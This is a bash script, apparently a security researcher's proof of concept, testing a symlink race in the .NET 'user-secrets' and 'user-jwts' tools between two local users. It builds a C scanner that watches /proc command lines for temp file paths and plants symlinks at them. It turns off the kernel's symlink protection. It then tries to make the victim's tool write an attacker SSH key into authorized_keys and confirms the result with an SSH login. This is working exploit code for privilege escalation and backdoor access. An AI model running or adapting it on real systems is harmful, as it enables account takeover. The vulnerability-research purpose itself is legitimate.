#!/bin/bash
# Synthetic, inert two-UID temp-path probe with kernel-protection controls.
set -u

WORK=/tmp/v5e021
rm -rf "$WORK"
mkdir -p "$WORK/proj" "$WORK/hook" "$WORK/fbslow" "$WORK/fb2"
chmod 755 "$WORK"

echo "UTC_START=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "VICTIM_UID=$(id -u)"
echo "PROTECTED_SYMLINKS=$(cat /proc/sys/fs/protected_symlinks 2>/dev/null || echo unknown)"
echo "PROTECTED_HARDLINKS=$(cat /proc/sys/fs/protected_hardlinks 2>/dev/null || echo unknown)"
echo "KERNEL=$(uname -r)"
dotnet --version
dotnet user-secrets --help 2>&1 | head -1

if ! id -u v5e021atk >/dev/null 2>&1; then
  sudo useradd -m -s /bin/bash v5e021atk
fi
sudo -H -u v5e021atk mkdir -p /home/v5e021atk/.ssh
if [ ! -f /home/v5e021atk/.ssh/id_ed25519 ]; then
  sudo -H -u v5e021atk ssh-keygen -q -t ed25519 -N '' -f /home/v5e021atk/.ssh/id_ed25519
fi
PUBKEY="$(sudo cat /home/v5e021atk/.ssh/id_ed25519.pub)"
echo "ATTACKER_UID=$(id -u v5e021atk) VICTIM_UID=$(id -u)"

cat > "$WORK/proj/global.json" <<'JSON'
{ "sdk": { "version": "11.0.101", "rollForward": "disable" } }
JSON
cat > "$WORK/proj/Program.cs" <<'CS'
Console.WriteLine("INERT");
CS
cat > "$WORK/hook/HookProbe.csproj" <<'XML'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net11.0</TargetFramework>
    <UserSecretsId>V5E021-HOOK-LINE-cc</UserSecretsId>
  </PropertyGroup>
  <Target Name="V5E021Delay" BeforeTargets="_ExtractUserSecretsMetadata">
    <Exec Command="sleep 5" />
  </Target>
</Project>
XML
cp "$WORK/proj/Program.cs" "$WORK/hook/Program.cs"
cp "$WORK/proj/global.json" "$WORK/hook/global.json"

cat > "$WORK/fb2/global.json" <<'JSON'
{ "sdk": { "version": "11.0.101", "rollForward": "disable" } }
JSON
python3 - "$PUBKEY" <<'PY' > "$WORK/fb2/SlowApp.cs"
import sys
key = sys.argv[1]
print(f'#:property UserSecretsId="{key}"')
for i in range(20000):
    print(f'#:property V5E021P{i}=x')
print('')
print('Console.WriteLine("INERT");')
PY

cat > "$WORK/scanner.c" <<'CEOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>

static const char *keys[2] = {"_UserSecretsMetadataFile=", "getResultOutputFile="};
static const char *kinds[2] = {"meta", "result"};

static void stamp(char *buf, size_t n) {
    struct timespec rt; clock_gettime(CLOCK_REALTIME, &rt);
    struct tm tmv; gmtime_r(&rt.tv_sec, &tmv);
    snprintf(buf, n, "%02d:%02d:%02d.%03ld", tmv.tm_hour, tmv.tm_min, tmv.tm_sec, rt.tv_nsec / 1000000L);
}

int main(int argc, char **argv) {
    if (argc < 4) return 2;
    const char *target = argv[1];
    const char *logpath = argv[2];
    double seconds = atof(argv[3]);
    FILE *log = fopen(logpath, "a");
    if (!log) return 3;
    setvbuf(log, NULL, _IOLBF, 0);
    char ts[32]; stamp(ts, sizeof(ts));
    fprintf(log, "%s READY uid=%d target=%s\n", ts, (int)getuid(), target);
    struct timespec start; clock_gettime(CLOCK_MONOTONIC, &start);
    char seen[256][256];
    int seen_count = 0;
    for (;;) {
        struct timespec now; clock_gettime(CLOCK_MONOTONIC, &now);
        double elapsed = (now.tv_sec - start.tv_sec) + (now.tv_nsec - start.tv_nsec) / 1000000000.0;
        if (elapsed > seconds) break;
        DIR *d = opendir("/proc");
        if (!d) continue;
        struct dirent *e;
        while ((e = readdir(d)) != NULL) {
            if (e->d_name[0] < '0' || e->d_name[0] > '9') continue;
            char p[64];
            snprintf(p, sizeof(p), "/proc/%s/cmdline", e->d_name);
            int fd = open(p, O_RDONLY);
            if (fd < 0) continue;
            char buf[8192];
            ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n <= 0) continue;
            char comm[64] = "?";
            char cp[64];
            snprintf(cp, sizeof(cp), "/proc/%s/comm", e->d_name);
            int cfd = open(cp, O_RDONLY);
            if (cfd >= 0) {
                ssize_t cn = read(cfd, comm, sizeof(comm) - 1);
                close(cfd);
                if (cn > 0) {
                    comm[cn] = 0;
                    char *nl = strchr(comm, '\n');
                    if (nl) *nl = 0;
                }
            }
            buf[n] = 0;
            ssize_t off = 0;
            while (off < n) {
                const char *tok = buf + off;
                size_t tl = strnlen(tok, (size_t)(n - off));
                for (int k = 0; k < 2; k++) {
                    size_t kl = strlen(keys[k]);
                    const char *found = strstr(tok, keys[k]);
                    if (found != NULL) {
                        const char *val = found + kl;
                        size_t vl = strlen(val);
                        if (vl > 0 && vl < 500 && val[0] == '/') {
                            char path[512];
                            memcpy(path, val, vl); path[vl] = 0;
                            int known = 0;
                            for (int si = 0; si < seen_count; si++) {
                                if (strcmp(seen[si], path) == 0) { known = 1; break; }
                            }
                            if (!known && seen_count < 256) {
                                strncpy(seen[seen_count], path, 255);
                                seen[seen_count][255] = 0;
                                seen_count++;
                                stamp(ts, sizeof(ts));
                                if (symlink(target, path) == 0) {
                                    fprintf(log, "%s SEEN+PLANTED uid=%d kind=%s pid=%s comm=%s path=%s target=%s\n",
                                            ts, (int)getuid(), kinds[k], e->d_name, comm, path, target);
                                } else {
                                    fprintf(log, "%s SEEN uid=%d kind=%s pid=%s comm=%s path=%s target=%s symlink_errno=%d\n",
                                            ts, (int)getuid(), kinds[k], e->d_name, comm, path, target, errno);
                                }
                                fflush(log);
                            }
                        }
                    }
                }
                off += (ssize_t)tl + 1;
            }
        }
        closedir(d);
    }
    stamp(ts, sizeof(ts));
    fprintf(log, "%s SCAN_DONE\n", ts);
    fclose(log);
    return 0;
}
CEOF
gcc -O2 -o "$WORK/scanner" "$WORK/scanner.c" && chmod 755 "$WORK/scanner"
echo "SCANNER_BUILD_RC=$?"

# --- direct kernel-protection tests (no tool involved) ---
DT="$WORK/direct-target"
printf 'ORIGINAL\n' > "$DT"; chmod 600 "$DT"
DL="/tmp/v5e021-direct-link"
sudo -u v5e021atk ln -sfn "$DT" "$DL"
printf 'runner-append\n' >> "$DL" 2>/tmp/v5e021-direct-runner.err
RO="$?"
echo "DIRECT_DEFAULT_RUNNER_RC=$RO TARGET=$(tr '\n' '|' < "$DT") ERR=$(head -1 /tmp/v5e021-direct-runner.err 2>/dev/null)"
printf 'root-append\n' | sudo tee -a "$DL" >/dev/null 2>/tmp/v5e021-direct-root.err
RR=$?
echo "DIRECT_DEFAULT_ROOT_RC=$RR TARGET=$(tr '\n' '|' < "$DT") ERR=$(head -1 /tmp/v5e021-direct-root.err 2>/dev/null)"

SH="$WORK/shared"
mkdir -p "$SH"; chmod 0777 "$SH"
ST="$SH/direct-target"
printf 'ORIGINAL\n' > "$ST"; chmod 600 "$ST"
sudo -u v5e021atk ln -sfn "$ST" "$SH/direct-link"
printf 'shared-append\n' >> "$SH/direct-link" 2>"$WORK/direct-shared.err"
SR=$?
echo "DIRECT_NONSTICKY_RC=$SR TARGET=$(tr '\n' '|' < "$ST") ERR=$(head -1 "$WORK/direct-shared.err" 2>/dev/null)"

# --- scanner start/stop ---
TARGET="$WORK/marker-target"
start_scan() {
  local log="$1" secs="$2"
  rm -f "$log"
  sudo -u v5e021atk "$WORK/scanner" "$TARGET" "$log" "$secs" &
  local i
  for i in $(seq 1 50); do grep -q READY "$log" 2>/dev/null && break; sleep 0.1; done
}
stop_scan() {
  sudo pkill -f "$WORK/scanner" 2>/dev/null || true
  sleep 0.3
}
dump_scan() {
  local log="$1"
  echo "SCAN_LOG_BEGIN $log"
  grep -E "READY|SEEN|PLANTED|SCAN_DONE" "$log" 2>/dev/null | head -20
  echo "SCAN_LOG_END $log"
}
run_hook() {
  local label="$1" log="$2" tmpenv="$3"
  printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
  start_scan "$log" 60
  cd "$WORK/hook" || return
  dotnet restore HookProbe.csproj --nologo > "restore-$label.log" 2>&1
  printf 'ORIGINAL\n' > "$TARGET"; chmod 600 "$TARGET"
  echo "${label}_START=$(date -u +%H:%M:%S.%N)"
  if [ -n "$tmpenv" ]; then
    TMPDIR="$tmpenv" dotnet user-secrets list --project HookProbe.csproj --verbose > "$label.log" 2>&1
  else
    dotnet user-secrets list --project HookProbe.csproj --verbose > "$label.log" 2>&1
  fi
  local rc=$?
  echo "${label}_END=$(date -u +%H:%M:%S.%N) rc=$rc"
  stop_scan
  echo "${label}_TARGET=$(tr '\n' '|' < "$TARGET")"
  echo "${label}_LOG_HEAD=$(head -6 "$label.log" | tr '\n' '|' | cut -c1-800)"
  echo "${label}_LOG_ERRS=$(grep -iE 'permission|denied|error|exception|not found' "$label.log" | head -3 | tr '\n' '|' | cut -c1-800)"
  dump_scan "$log"
}

# --- default config, target-delay project ---
run_hook HOOK_DEFAULT /tmp/v5e021-hook-default.log ""

# --- non-default: kernel protection disabled ---
OLD_PS=$(cat /proc/sys/fs/protected_symlinks 2>/dev/null || echo 1)
if sudo sysctl -w fs.protected_symlinks=0 >/tmp/v5e021-sysctl.log 2>&1; then
  echo "SYSCTL_SET=OK value=$(cat /proc/sys/fs/protected_symlinks)"
else
  echo "SYSCTL_SET=FAILED $(head -1 /tmp/v5e021-sysctl.log)"
fi
run_hook HOOK_PS0 /tmp/v5e021-hook-ps0.log ""

# --- non-default: private-free shared non-sticky TMPDIR with protection on ---
sudo sysctl -w fs.protected_symlinks=1 >/dev/null 2>&1 || true
run_hook HOOK_NONSTICKY /tmp/v5e021-hook-nonsticky.log "$SH"

# --- downstream, only if kernel protection is off ---
sudo sysctl -w fs.protected_symlinks=0 >/dev/null 2>&1 || true
echo "DOWNSTREAM_PS=$(cat /proc/sys/fs/protected_symlinks 2>/dev/null || echo unknown)"
cd "$WORK/fb2" || exit 1
AUTH="/home/runner/.ssh/authorized_keys"
mkdir -p /home/runner/.ssh; chmod 700 /home/runner/.ssh
printf 'ORIGINAL-AUTH\n' > "$AUTH"; chmod 600 "$AUTH"
if ! command -v sshd >/dev/null 2>&1; then
  sudo apt-get update -qq >/dev/null 2>&1
  sudo apt-get install -y -qq openssh-server >/dev/null 2>&1
fi
sudo mkdir -p /run/sshd
sudo ssh-keygen -A >/dev/null 2>&1
sudo /usr/sbin/sshd -p 2222 \
  -o PasswordAuthentication=no -o PubkeyAuthentication=yes -o PermitRootLogin=no \
  -o AuthorizedKeysFile=.ssh/authorized_keys -o StrictModes=yes \
  -o PidFile=/tmp/v5e021-sshd.pid -E /tmp/v5e021-sshd.log 2>/dev/null || true
sleep 1
echo "SSHD_PRESENT=$(pgrep -c sshd 2>/dev/null || echo 0)"
ssh_try() {
  sudo -H -u v5e021atk ssh -i /home/v5e021atk/.ssh/id_ed25519 -p 2222 \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o BatchMode=yes -o PasswordAuthentication=no -o ConnectTimeout=5 \
    runner@127.0.0.1 'id -un; printf V5E021_SSH_OK' 2>&1
}
BEFORE_OUT="$(ssh_try)"; BEFORE_RC=$?
echo "SSH_BEFORE_RC=$BEFORE_RC"
echo "SSH_BEFORE_OUT=$(printf '%s' "$BEFORE_OUT" | tr '\n' '|' | cut -c1-250)"
dotnet restore SlowApp.cs --nologo > fb2-restore.log 2>&1
echo "FB2_RESTORE_RC=$?"
AUTH_TARGET="$AUTH"
rm -f /tmp/v5e021-auth-scan.log
sudo -u v5e021atk "$WORK/scanner" "$AUTH_TARGET" /tmp/v5e021-auth-scan.log 90 &
for i in $(seq 1 50); do grep -q READY /tmp/v5e021-auth-scan.log 2>/dev/null && break; sleep 0.1; done
AUTH_HITS=0
DS_ENV=""
if [ "$(cat /proc/sys/fs/protected_symlinks 2>/dev/null || echo unknown)" != "0" ]; then DS_ENV="$SH"; fi
echo "DOWNSTREAM_TMPDIR=$DS_ENV"
for i in $(seq 1 8); do
  printf 'ORIGINAL-AUTH\n' > "$AUTH"; chmod 600 "$AUTH"
  echo "AUTH_START_$i=$(date -u +%H:%M:%S.%N)"
  if [ -n "$DS_ENV" ]; then
    TMPDIR="$DS_ENV" dotnet user-jwts list --file SlowApp.cs > "auth-$i.log" 2>&1
  else
    dotnet user-jwts list --file SlowApp.cs > "auth-$i.log" 2>&1
  fi
  rc=$?
  echo "AUTH_END_$i=$(date -u +%H:%M:%S.%N) rc=$rc"
  if grep -q 'ssh-ed25519' "$AUTH"; then echo "AUTH_HIT_$i=YES"; AUTH_HITS=1; break; fi
done
stop_scan
echo "AUTH_HITS=$AUTH_HITS AUTH_HEAD=$(head -1 "$AUTH" | cut -c1-100)"
echo "AUTH_LOG1=$(head -4 auth-1.log | tr '\n' '|' | cut -c1-500)"
grep -E "READY|SEEN|PLANTED|SCAN_DONE" /tmp/v5e021-auth-scan.log 2>/dev/null | head -15
AFTER_OUT="$(ssh_try)"; AFTER_RC=$?
echo "SSH_AFTER_RC=$AFTER_RC"
echo "SSH_AFTER_OUT=$(printf '%s' "$AFTER_OUT" | tr '\n' '|' | cut -c1-250)"

sudo sysctl -w fs.protected_symlinks="$OLD_PS" >/dev/null 2>&1 || true
echo "FINAL_PROTECTED_SYMLINKS=$(cat /proc/sys/fs/protected_symlinks 2>/dev/null || echo unknown)"
echo "UTC_END=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
